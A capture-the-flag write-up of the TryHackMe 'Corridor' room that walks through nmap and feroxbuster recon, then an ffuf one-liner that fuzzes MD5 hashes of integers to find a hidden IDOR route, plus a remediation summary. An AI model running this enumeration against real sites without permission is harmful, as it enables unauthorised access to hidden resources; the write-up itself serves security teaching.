# THM Corridor — Write-Up

**Platform:** TryHackMe  
**Category:** Web / IDOR  
**Difficulty:** Easy  

---

## Overview

Corridor is a web challenge focused on Insecure Direct Object Reference (IDOR) via MD5-hashed route identifiers. The application exposes room endpoints using MD5 hashes of sequential integers — allowing an attacker to enumerate hidden routes by generating and fuzzing those hashes.

---

## Enumeration

### Port Scan — Nmap

```bash
nmap -sV -sC -p- <target_ip>
```

**Result:**

```
80/tcp open  http  Werkzeug httpd 2.0.3 (Python 3.10.2)
```

Only port 80 is open, running a Python Werkzeug web server — typical of a Flask-based application.

---

### Directory Discovery — Feroxbuster

```bash
feroxbuster -u http://<target_ip>/
```

**Result:**

```
200 GET  http://<target_ip>/static/css/main.css
200 GET  http://<target_ip>/static/img/corridor.png
200 GET  http://<target_ip>/
```

Nothing interesting from directory brute-force — just static assets. Time to look at the page source.

---

## Source Code Analysis

Inspecting the page source reveals a series of hyperlinks, each pointing to a URL path that looks like this:

```
/c4ca4238a0b923820dcc509a6f75849b
/c81e728d9d4c2f636f067f89cc14862c
/eccbc87e4b5ce2fe28308fd9f2a7baf3
...
```

These are MD5 hashes. Decoding them:

| Hash | Plaintext |
|------|-----------|
| `c4ca4238a0b923820dcc509a6f75849b` | 1 |
| `c81e728d9d4c2f636f067f89cc14862c` | 2 |
| `eccbc87e4b5ce2fe28308fd9f2a7baf3` | 3 |
| `a87ff679a2f3e71d9181a67b7542122c` | 4 |
| `e4da3b7fbbce2345d7772b0674a318d5` | 5 |
| `1679091c5a880faf6fb5e6087eb1b2dc` | 6 |
| `8f14e45fceea167a5a36dedd4bea2543` | 7 |
| `45c48cce2e2d7fbdea1afc51c7c6ad26` | 8 |
| `d3d9446802a44259755d38e6d163e820` | 9 |
| `c20ad4d76fe97759aa27a0c99bff6710` | 10 |
| `6512bd43d9caa6e02c990b0a82652dca` | 11 |
| `c9f0f895fb98ab9159f51fd0297e236d` | 12 |
| `c51ce410c124a10e0db5e4b97fc2af39` | 13 |

The application is using MD5 hashes of integers as route identifiers — a textbook IDOR vulnerability. The question becomes: **is there a route for `0`, or any other number not shown in the visible links?**

---

## Exploitation — IDOR via MD5 Fuzzing

Generate MD5 hashes for integers 0–1000 on the fly and fuzz the web server with `ffuf`:

```bash
ffuf -u http://<target_ip>/FUZZ \
  -w <(seq 0 1000 | while read n; do echo -n "$n" | md5sum | cut -d' ' -f1; done)
```

**Results (all 200s):**

```
d3d9446802a44259755d38e6d163e820  [Size: 632]   → 9
c4ca4238a0b923820dcc509a6f75849b  [Size: 632]   → 1
...
cfcd208495d565ef66e7dff9f98764da  [Size: 797]   → 0   ← ANOMALY
```

Every visible room returns a response of **632 bytes**. The hash `cfcd208495d565ef66e7dff9f98764da` (MD5 of `0`) returns **797 bytes** — a larger, distinct response not linked anywhere in the UI.

---

## Flag Retrieval

```bash
curl http://<target_ip>/cfcd208495d565ef66e7dff9f98764da
```

The response contains the flag. 🎉

---

## Vulnerability Summary

| Field | Detail |
|-------|--------|
| **Vulnerability** | Insecure Direct Object Reference (IDOR) |
| **CWE** | CWE-639 — Authorization Bypass Through User-Controlled Key |
| **Root Cause** | Sequential integer IDs obfuscated with MD5 hashes, no access control enforced server-side |
| **Impact** | Access to hidden/unauthorized resources |
| **Remediation** | Enforce server-side authorization checks; use unpredictable, cryptographically random identifiers (UUIDs) rather than hashed sequential integers |

---

## Key Takeaway

MD5 hashing sequential integers is **not security** — it's obscurity. An attacker only needs to know the hash function (trivially identified from the hash length/format) and brute-force the input space. True IDOR prevention requires server-side access control, not client-side obfuscation of predictable IDs.